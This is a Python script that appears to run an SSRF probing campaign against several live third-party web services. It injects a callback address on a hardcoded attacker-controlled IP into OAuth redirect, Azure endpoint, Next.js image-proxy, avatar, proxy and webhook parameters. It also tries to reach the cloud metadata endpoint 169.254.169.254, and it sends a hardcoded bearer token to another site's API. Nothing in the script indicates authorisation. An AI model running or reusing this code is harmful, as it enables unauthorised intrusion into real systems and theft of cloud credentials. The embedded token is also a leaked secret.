#!/usr/bin/env python3
import ssl, time, json, urllib.request, urllib.error, urllib.parse, datetime

HUB = "http://176.53.158.34"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE


def req(url, method="GET", body=None, headers=None, timeout=15):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h.setdefault("Content-Type", "application/json")
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            b = resp.read(20000)
            return resp.status, round(time.time() - t0, 2), resp.headers.get("content-type", ""), b.decode("utf-8", "replace")[:1200]
    except urllib.error.HTTPError as e:
        b = e.read(20000)
        return e.code, round(time.time() - t0, 2), e.headers.get("content-type", ""), b.decode("utf-8", "replace")[:1200]
    except Exception as e:
        return 0, round(time.time() - t0, 2), "", repr(e)[:300]


def show(name, res):
    st, dt, ct, b = res
    print(f"{name} | {st} | {dt}s | {ct} | {b.replace(chr(10), ' ')[:900]}", flush=True)


print("START ssrf246001", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)

show("hub-start", req(HUB + "/api/x/246001-runner-start"))

B1 = "https://1keys.ai"
show("1k oauth/url mode=vt", req(B1 + "/api/user/oauth/url?mode=vt"))
show("1k oauth/url redirect_uri", req(B1 + "/api/user/oauth/url?mode=vt&redirect_uri=" + HUB + "/api/x/246001-1k-redir"))
show("1k azure creds POST", req(B1 + "/api/user/vendors/azure/credentials", "POST",
     {"endpoint": HUB + "/api/x/246001-1k-az", "api_key": "sk-test", "models": ["gpt-4o"], "name": "t"}))
show("1k oauth/onboard POST", req(B1 + "/api/user/oauth/onboard", "POST", {"code": "x", "state": "y", "mode": "vt", "notes": "t"}))
show("1k auth/me", req(B1 + "/api/auth/me"))

B2 = "https://richguyone.com"
show("rg _next/image hub", req(B2 + "/_next/image?url=" + urllib.parse.quote(HUB + "/api/x/246001-rg-img", safe="") + "&w=64&q=75"))
show("rg _next/image imds", req(B2 + "/_next/image?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/", safe="") + "&w=64&q=75"))
show("rg avatar anon", req(B2 + "/api/avatar?u=" + urllib.parse.quote(HUB + "/api/x/246001-rg-av", safe="")))
show("rg proxy-test anon", req(B2 + "/api/kvtgemeni/google/proxy-test", "POST",
     {"taskId": 1, "protocol": "socks5", "proxyUrl": "socks5://176.53.158.34:1080"}))
show("rg webhook-test anon", req(B2 + "/api/kvtgemeni/google/webhook-test", "POST",
     {"taskId": 1, "platform": "telegram", "webhookUrl": HUB + "/api/x/246001-rg-wh", "chatId": "1", "secret": "a", "keyword": "b"}))
show("rg alert-settings anon", req(B2 + "/api/alert-settings"))

B3 = "https://g.hotkey.top"
show("g session", req(B3 + "/api/session"))
show("g google/url anon", req(B3 + "/api/auth/google/url?account_id=1&owner_id=1"))
show("g proxies/check anon", req(B3 + "/api/proxies/check", "POST", {"ids": [1]}))
show("g upload-settings/test anon", req(B3 + "/api/upload-settings/test", "POST", {}))
show("g gemini-test anon", req(B3 + "/api/gemini-test", "POST", {"project_id": "x"}))
show("g turnstile-config", req(B3 + "/api/turnstile-config"))

SAT = "sat_meEkf-q3XIDmUtvYoS535VhGy8VRLWYwOlZGcm0r50k"
show("apikey upload-options", req("https://www.apikey.im/api/v1/supplier-api/upload-options", headers={"Authorization": "Bearer " + SAT}))

print("DONE ssrf246001", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
